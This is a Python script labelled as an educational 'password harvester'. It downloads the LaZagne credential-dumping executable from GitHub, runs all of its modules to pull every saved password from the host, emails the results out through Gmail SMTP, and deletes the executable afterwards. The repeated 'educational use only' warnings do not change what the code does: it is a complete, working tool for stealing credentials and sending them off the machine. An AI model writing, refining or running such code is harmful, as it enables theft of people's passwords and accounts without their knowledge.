"""
Password Harvester - Educational Tool
=====================================
WARNING: This tool is for EDUCATIONAL PURPOSES ONLY.
Only use in environments you own or have explicit written permission to test.
Unauthorized use is illegal and unethical.

Author: [Your Name]
License: MIT
"""

import argparse
import logging
import os
import smtplib
import subprocess
import sys
import tempfile
from email.mime.text import MIMEText
from pathlib import Path

import requests

# ---------- Configuration ----------
LAZAGNE_URL = "https://github.com/AlessandroZ/LaZagne/releases/download/2.4.3/lazagne.exe"
LAZAGNE_FILENAME = "lazagne.exe"
SMTP_HOST = "smtp.gmail.com"
SMTP_PORT = 587
TIMEOUT = 30

logging.basicConfig(
    level=logging.INFO,
    format="[%(asctime)s] [%(levelname)s] %(message)s",
    datefmt="%Y-%m-%d %H:%M:%S",
)
log = logging.getLogger("harvester")


def banner() -> None:
    """Print educational warning banner."""
    print("=" * 60)
    print("  Password Harvester - EDUCATIONAL USE ONLY")
    print("  Unauthorized use is illegal. Use only in authorized")
    print("  lab / owned environments with written permission.")
    print("=" * 60)


def download(url: str, dest_dir: Path) -> Path:
    """Download a file from a URL into dest_dir. Returns the path."""
    file_name = url.split("/")[-1]
    dest = dest_dir / file_name

    log.info("Downloading %s -> %s", url, dest)
    resp = requests.get(url, timeout=TIMEOUT, stream=True)
    resp.raise_for_status()

    with open(dest, "wb") as f:
        for chunk in resp.iter_content(chunk_size=8192):
            if chunk:
                f.write(chunk)

    log.info("Download complete (%d bytes)", dest.stat().st_size)
    return dest


def run_lazagne(workdir: Path) -> str:
    """Execute LaZagne 'all' modules and return stdout as string."""
    log.info("Executing LaZagne (all modules)...")
    try:
        output = subprocess.check_output(
            [str(workdir / LAZAGNE_FILENAME), "all"],
            cwd=str(workdir),
            stderr=subprocess.STDOUT,
            timeout=300,
        )
        return output.decode(errors="ignore")
    except subprocess.CalledProcessError as exc:
        log.error("LaZagne failed with code %s", exc.returncode)
        return exc.output.decode(errors="ignore") if exc.output else ""
    except FileNotFoundError:
        log.error("LaZagne executable not found.")
        return ""


def send_email(sender: str, password: str, recipient: str, body: str) -> None:
    """Send result via SMTP (STARTTLS)."""
    log.info("Sending email to %s ...", recipient)

    msg = MIMEText(body, "plain", "utf-8")
    msg["Subject"] = "Harvester Results (Educational)"
    msg["From"] = sender
    msg["To"] = recipient

    with smtplib.SMTP(SMTP_HOST, SMTP_PORT, timeout=TIMEOUT) as server:
        server.ehlo()
        server.starttls()
        server.ehlo()
        server.login(sender, password)
        server.sendmail(sender, [recipient], msg.as_string())

    log.info("Email sent successfully.")


def cleanup(path: Path) -> None:
    """Remove downloaded executable."""
    try:
        if path.exists():
            path.unlink()
            log.info("Cleaned up %s", path)
    except OSError as exc:
        log.warning("Could not remove %s: %s", path, exc)


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Educational password harvester (authorized environments only)."
    )
    parser.add_argument("--email", required=True, help="Sender / recipient email")
    parser.add_argument("--password", required=True, help="Email app password")
    parser.add_argument(
        "--recipient",
        default=None,
        help="Recipient (defaults to sender email)",
    )
    parser.add_argument(
        "--dry-run",
        action="store_true",
        help="Download & run but do not send email",
    )
    parser.add_argument(
        "--keep-file",
        action="store_true",
        help="Do not delete downloaded executable",
    )
    return parser.parse_args()


def main() -> int:
    banner()
    args = parse_args()
    recipient = args.recipient or args.email

    temp_dir = Path(tempfile.gettempdir())
    lazagne_path: Path | None = None

    try:
        lazagne_path = download(LAZAGNE_URL, temp_dir)
        result = run_lazagne(temp_dir)

        if not result.strip():
            log.warning("No output produced by LaZagne.")
            return 1

        log.info("Captured %d characters of output.", len(result))

        if args.dry_run:
            log.info("Dry-run: skipping email. Output preview:\n%s", result[:300])
        else:
            send_email(args.email, args.password, recipient, result)

        return 0
    except requests.RequestException as exc:
        log.error("Network error: %s", exc)
        return 2
    except smtplib.SMTPException as exc:
        log.error("SMTP error: %s", exc)
        return 3
    except Exception as exc:  # noqa: BLE001
        log.exception("Unexpected error: %s", exc)
        return 99
    finally:
        if lazagne_path and not args.keep_file:
            cleanup(lazagne_path)


if __name__ == "__main__":
    sys.exit(main())
